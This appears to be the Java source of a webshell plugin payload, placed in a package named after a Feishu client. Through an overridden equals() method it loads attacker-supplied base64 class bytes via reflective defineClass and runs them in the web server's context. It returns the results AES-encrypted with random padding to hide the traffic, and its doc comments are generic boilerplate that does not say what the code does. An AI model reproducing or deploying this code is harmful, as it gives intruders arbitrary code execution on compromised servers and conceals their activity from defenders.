package com.feishu.client.payload.java;

import com.unboundid.util.StaticUtils;
import java.io.ByteArrayOutputStream;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.util.ArrayList;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Random;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import com.feishu.client.core.AppConstants;

public class Plugin implements Runnable {
    public static String taskID;
    public static String action;
    public static String payload;
    private Object Request;
    private Object Response;
    private Object Session;
    private Object payloadObj;
    private Method payloadMethod;
    private Map<String, Object> taskResult;

    public Plugin() {
    }

    public Plugin(Object payloadObj, Method payloadMethod, Map<String, Object> taskResult) {
        this.payloadObj = payloadObj;
        this.payloadMethod = payloadMethod;
        this.taskResult = taskResult;
    }

    /**
     * 作为入口方法接收上下文并触发结果写出。
     *
     * @param obj obj 参数
     * @return 处理后的结果数据
     */
    public boolean equals(Object obj) {
        Object pluginBody;
        Map<String, Object> result = new HashMap<>();
        try {
            try {
                fillContext(obj);
                if (action.equals("submit")) {
                    if (payload.equals("") && (pluginBody = sessionGetAttribute(this.Session, taskID + "_body")) != null) {
                        payload = pluginBody.toString();
                        sessionSetAttribute(this.Session, taskID + "_body", null);
                    }
                    Map<String, Object> taskResult = (Map) sessionGetAttribute(this.Session, taskID);
                    if (taskResult != null && taskResult.get("running").toString().equals("true")) {
                        throw new Exception("同一个插件只允许同时运行一个任务。");
                    }
                    Map<String, Object> taskResult2 = new HashMap<>();
                    sessionSetAttribute(this.Session, taskID, taskResult2);
                    Object classLoader = getClass().getClassLoader();
                    Method method = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, Integer.TYPE, Integer.TYPE);
                    method.setAccessible(true);
                    byte[] payloadData = base64decode(payload);
                    Class payloadCls = (Class) method.invoke(classLoader, payloadData, 0, Integer.valueOf(payloadData.length));
                    Object payloadObj = payloadCls.newInstance();
                    Method payloadMethod = payloadCls.getDeclaredMethod("execute", Map.class);
                    taskResult2.put("running", "true");
                    taskResult2.put("result", "");
                    payloadMethod.setAccessible(true);
                    new Thread(new Plugin(payloadObj, payloadMethod, taskResult2)).start();
                    result.put("msg", "任务提交成功");
                    result.put("status", "success");
                } else if (action.equals("exec")) {
                    Map<String, Object> taskResult3 = (Map) sessionGetAttribute(this.Session, taskID);
                    if (taskResult3 != null && taskResult3.get("running").toString().equals("true")) {
                        throw new Exception("同一个插件只允许同时运行一个任务。");
                    }
                    Map<String, Object> taskResult4 = new HashMap<>();
                    sessionSetAttribute(this.Session, taskID, taskResult4);
                    Object classLoader2 = getClass().getClassLoader();
                    Method method2 = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, Integer.TYPE, Integer.TYPE);
                    method2.setAccessible(true);
                    byte[] payloadData2 = base64decode(payload);
                    Class payloadCls2 = (Class) method2.invoke(classLoader2, payloadData2, 0, Integer.valueOf(payloadData2.length));
                    Object payloadObj2 = payloadCls2.newInstance();
                    Method payloadMethod2 = payloadCls2.getDeclaredMethod("execute", Map.class);
                    taskResult4.put("running", "true");
                    taskResult4.put("result", "");
                    payloadMethod2.setAccessible(true);
                    try {
                        payloadMethod2.invoke(payloadObj2, taskResult4);
                        taskResult4.put("running", "false");
                        result.put("msg", buildTaskResult(taskResult4, true));
                        result.put("status", "success");
                    } catch (InvocationTargetException e) {
                        taskResult4.put("running", "false");
                        result.put("msg", e.getTargetException().getMessage());
                        result.put("status", "fail");
                    } catch (Exception e2) {
                        taskResult4.put("running", "false");
                        result.put("msg", e2.getMessage());
                        result.put("status", "fail");
                    }
                } else if (action.equals("getResult")) {
                    Map<String, Object> taskResult5 = (Map) sessionGetAttribute(this.Session, taskID);
                    result.put("msg", buildTaskResult(taskResult5, true));
                    result.put("status", "success");
                } else if (action.equals("stop")) {
                    Map<String, Object> taskResult6 = (Map) sessionGetAttribute(this.Session, taskID);
                    taskResult6.put("running", "false");
                    result.put("msg", "success");
                    result.put("status", "success");
                } else if (action.equals("append")) {
                    synchronized (this) {
                        Object pluginBody2 = sessionGetAttribute(this.Session, taskID + "_body");
                        if (pluginBody2 == null) {
                            sessionSetAttribute(this.Session, taskID + "_body", payload);
                        } else {
                            sessionSetAttribute(this.Session, taskID + "_body", pluginBody2 + payload);
                        }
                    }
                    result.put("status", "success");
                }
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    write.invoke(so, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                    return true;
                } catch (Exception e3) {
                    return true;
                }
            } catch (Throwable e4) {
                result.put("msg", e4.getMessage());
                result.put("status", "fail");
                try {
                    Object so2 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write2 = so2.getClass().getMethod("write", byte[].class);
                    write2.invoke(so2, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so2.getClass().getMethod("flush", new Class[0]).invoke(so2, new Object[0]);
                    so2.getClass().getMethod("close", new Class[0]).invoke(so2, new Object[0]);
                } catch (Exception e5) {
                }
                return true;
            }
        } catch (Throwable th) {
            try {
                Object so3 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write3 = so3.getClass().getMethod("write", byte[].class);
                write3.invoke(so3, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                so3.getClass().getMethod("flush", new Class[0]).invoke(so3, new Object[0]);
                so3.getClass().getMethod("close", new Class[0]).invoke(so3, new Object[0]);
            } catch (Exception e6) {
            }
            throw th;
        }
    }

    /**
     * 加密 Encrypt 相关数据或状态。
     *
     * @param bs bs 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, AppConstants.AES_ALGORITHM);
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        bos.write(getMagic());
        return bos.toByteArray();
    }

    /**
     * 构建 buildJson 相关数据或状态。
     *
     * @param entity entity 参数
     * @param encode encode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String buildJson(Map<String, Object> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                if (version.compareTo("1.9") >= 0) {
                    getClass();
                    Class<?> cls = Class.forName("java.util.Base64");
                    Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
                    value = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, value.getBytes("UTF-8"));
                } else {
                    getClass();
                    Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
                    value = ((String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, value.getBytes("UTF-8"))).replace(StaticUtils.EOL_LF, "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    /**
     * 构建 buildJsonArray 相关数据或状态。
     *
     * @param list list 参数
     * @param encode encode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String buildJsonArray(List<Map<String, Object>> list, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        sb.append(AppConstants.LEFT_BRACKET);
        for (Map<String, Object> entity : list) {
            sb.append(buildJson(entity, encode) + ",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("]");
        return sb.toString();
    }

    /**
     * 构建 buildTaskResult 相关数据或状态。
     *
     * @param taskResult taskResult 参数
     * @param encode encode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String buildTaskResult(Map<String, Object> taskResult, boolean encode) throws Exception {
        Map<String, Object> result = new HashMap<>();
        new StringBuilder();
        for (String key : taskResult.keySet()) {
            Object value = taskResult.get(key);
            if (value instanceof String) {
                result.put(key, value.toString());
            } else if (value instanceof HashMap) {
                result.put(key, buildJson((Map) value, encode));
            } else if (value instanceof ArrayList) {
                result.put(key, buildJsonArray((List) value, encode));
            }
        }
        return buildJson(result, true);
    }

    /**
     * 处理 base64encode 业务逻辑。
     *
     * @param clearText clearText 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String base64encode(String clearText) throws Exception {
        String result;
        String version = System.getProperty("java.version");
        if (version.compareTo("1.9") >= 0) {
            getClass();
            Class<?> cls = Class.forName("java.util.Base64");
            Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
            result = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, clearText.getBytes("UTF-8"));
        } else {
            getClass();
            Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
            String result2 = (String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, clearText.getBytes("UTF-8"));
            result = result2.replace(StaticUtils.EOL_LF, "").replace("\r", "");
        }
        return result;
    }

    /**
     * 处理 base64decode 业务逻辑。
     *
     * @param base64Text base64Text 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] base64decode(String base64Text) throws Exception {
        byte[] result;
        String version = System.getProperty("java.version");
        if (version.compareTo("1.9") >= 0) {
            getClass();
            Class<?> cls = Class.forName("java.util.Base64");
            Object Decoder = cls.getMethod("getDecoder", null).invoke(cls, null);
            result = (byte[]) Decoder.getClass().getMethod("decode", String.class).invoke(Decoder, base64Text);
        } else {
            getClass();
            Object Decoder2 = Class.forName("sun.misc.BASE64Decoder").newInstance();
            result = (byte[]) Decoder2.getClass().getMethod("decodeBuffer", String.class).invoke(Decoder2, base64Text);
        }
        return result;
    }

    /**
     * 填充 fillContext 相关数据或状态。
     *
     * @param obj obj 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map<String, Object> objMap = (Map) obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    /**
     * 处理 sessionGetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @return 处理后的结果数据
     */
    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 sessionSetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @param value value 参数
     */
    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception e) {
        }
    }

    /**
     * 处理 sessionGetAttributeNames 业务逻辑。
     *
     * @param session session 参数
     * @return 处理后的结果数据
     */
    private Enumeration sessionGetAttributeNames(Object session) {
        Enumeration result = null;
        try {
            result = (Enumeration) session.getClass().getMethod("getAttributeNames", new Class[0]).invoke(session, new Object[0]);
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 sessionRemoveAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     */
    private void sessionRemoveAttribute(Object session, String key) {
        try {
            session.getClass().getMethod("removeAttribute", new Class[0]).invoke(session, key);
        } catch (Exception e) {
        }
    }

    /**
     * 获取 getMagic 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; i++) {
            buf[i] = (byte) random.nextInt(256);
        }
        return buf;
    }

    /**
     * 运行 run 相关数据或状态。
     *
     */
    @Override // java.lang.Runnable
    public void run() {
        try {
            this.payloadMethod.invoke(this.payloadObj, this.taskResult);
        } catch (Exception e) {
            this.taskResult.put("running", "false");
            this.taskResult.put("error", "true");
            this.taskResult.put("result", "插件提交失败：" + e.getMessage());
            e.printStackTrace();
        }
    }
}
